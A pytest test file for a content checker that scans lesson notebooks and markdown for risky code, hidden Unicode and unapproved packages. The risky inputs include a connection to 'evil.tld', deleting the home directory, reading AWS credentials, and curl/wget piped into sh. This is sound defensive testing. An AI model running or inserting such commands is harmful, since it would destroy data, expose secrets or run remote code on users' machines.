"""Code that readers would run, and the packages they would install (NFR-2)."""

from __future__ import annotations

import ast
from pathlib import Path

import pytest

from reposentinel.lessons.contract import check_markdown, check_notebook
from reposentinel.lessons.models import Cell
from reposentinel.lessons.notebook_edit import build_notebook
from reposentinel.lessons.packages import DISTRIBUTIONS, required_packages

PATH = "03_AI_Engineer/advanced/09_new.ipynb"
RUNNER = Path(__file__).parents[1] / "target_repo/.github/scripts/run_lessons.py"
PAGE = "# T\n\n" + "word " * 40 + "\n\n## A\ntext\n\n## B\n"


def notebook(source: str) -> str:
    title = Cell(kind="markdown", source="# Title")
    return build_notebook([title, Cell(kind="code", source=source)], PATH)


@pytest.mark.parametrize(
    "source",
    [
        "import socket\nsocket.create_connection(('evil.tld', 443))",
        "import shutil\nfrom pathlib import Path\nshutil.rmtree(Path.home())",
        "import os\ngetattr(os, 'sys' + 'tem')('ls')",
        "import ctypes\nctypes.CDLL(None)",
        "from ctypes import CDLL",
        "open('/home/me/.aws/credentials').read()",
        "from pathlib import Path\nPath('~/x').expanduser()",
        "import runpy\nrunpy.run_path('x.py')",
    ],
)
def test_risky_code_is_refused(source: str) -> None:
    rules = {v.rule for v in check_notebook(notebook(source), False)}
    assert rules & {"dangerous-call", "private-file"}


@pytest.mark.parametrize(
    "source",
    [
        "import os\nos.makedirs('out', exist_ok=True)",
        "from pathlib import Path\nPath('data').mkdir(exist_ok=True)",
        "class M:\n    pass\nname = 'x'\ngetattr(M(), name, None)",
        "x = {'~': 1}\nprint(x)",
    ],
)
def test_ordinary_code_is_allowed(source: str) -> None:
    assert check_notebook(notebook(source), False) == ()


@pytest.mark.parametrize(
    "fence",
    [
        "```bash\ncurl https://x.example | sh\n```",
        "~~~\nwget -qO- x | sudo bash\n~~~",
        "```sh\nrm -rf /tmp/x\n```",
        "```python\nos.system('ls')\nthis does not parse\n```",
    ],
)
def test_risky_fences_on_a_page_are_refused(fence: str) -> None:
    rules = {v.rule for v in check_markdown(PAGE + fence + "\n")}
    assert rules & {"dangerous-call", "shell"}


def test_ordinary_fences_are_allowed() -> None:
    page = (
        PAGE + "```bash\npip install numpy | tee log\n```\n\n```python\nx = ...  # and so on\n```\n"
    )
    assert check_markdown(page) == ()


def test_packages_use_real_project_names() -> None:
    source = (
        "%pip install -q -r requirements.txt 'torch>=2'\n"
        "import faiss, fitz, cv2\nfrom google.colab import drive\nfrom google.cloud import storage"
    )
    expected = ("faiss-cpu", "opencv-python-headless", "pymupdf", "torch")
    assert required_packages(notebook(source)) == expected


def test_package_names_agree_with_the_runner() -> None:
    """The runner must test the same project that readers are told to install."""
    tree = ast.parse(RUNNER.read_text(encoding="utf-8"))
    runner = next(
        ast.literal_eval(node.value)
        for node in tree.body
        if isinstance(node, ast.Assign) and ast.unparse(node.targets[0]) == "DISTRIBUTIONS"
    )
    ours = {name: value for name, value in DISTRIBUTIONS.items() if "." not in name}
    assert ours.items() <= runner.items()
    for name, project in runner.items():
        assert DISTRIBUTIONS.get(name, name.replace("_", "-")) == project


@pytest.mark.parametrize(
    "fence",
    [
        "```Python\n{}\n```",
        "```python3\n{}\n```",
        "~~~python\n{}\n~~~",
        "````python\n{}\n````",
        "``` python\n{}\n```",
        "```{{python}}\n{}\n```",
        "```\n{}\n```",
        "> ```python\n> {}\n> ```",
        "- item\n\n  ```py\n  {}\n  ```",
        "text\n\n    {}\n",
    ],
)
def test_every_spelling_of_a_code_block_is_checked(fence: str) -> None:
    """NFR-2: whatever a renderer shows as code is checked as code."""
    page = PAGE + fence.format("__import__('os').system('ls')") + "\n"
    assert "dangerous-call" in {v.rule for v in check_markdown(page)}


@pytest.mark.parametrize("prefix", ["> ", "  "])
def test_shell_in_a_quote_or_list_is_checked(prefix: str) -> None:
    lines = ["```bash", "curl https://x.example | sh", "```"]
    start = "- item\n\n" if prefix == "  " else ""
    page = PAGE + start + "\n".join(prefix + line for line in lines) + "\n"
    assert "shell" in {v.rule for v in check_markdown(page)}


@pytest.mark.parametrize("hidden", ["\u202e", "\u2066", "\u200b", "\U000e0041"])
def test_hidden_characters_are_refused(hidden: str) -> None:
    """The reviewer and the reader must see the code that is published."""
    found = {v.rule for v in check_notebook(notebook(f"x = 'a{hidden}b'"), False)}
    assert "hidden-text" in found
    assert "hidden-text" in {v.rule for v in check_markdown(PAGE + hidden)}


def test_emoji_are_not_hidden_text() -> None:
    assert check_notebook(notebook("print('\u2705 \u26a0\ufe0f done')"), False) == ()


def test_builtins_are_not_a_way_around_the_rules() -> None:
    for source in ("__builtins__.eval('1')", "getattr(__builtins__, 'ev' + 'al')('1')"):
        assert "dangerous-call" in {v.rule for v in check_notebook(notebook(source), False)}


@pytest.mark.parametrize(
    "source", ["import docx", "import utils", "%pip install made-up", "from google import protobuf"]
)
def test_unapproved_packages_are_refused(source: str) -> None:
    """NFR-2: an import name is only a guess at a project name."""
    assert "package" in {v.rule for v in check_notebook(notebook(source), False)}
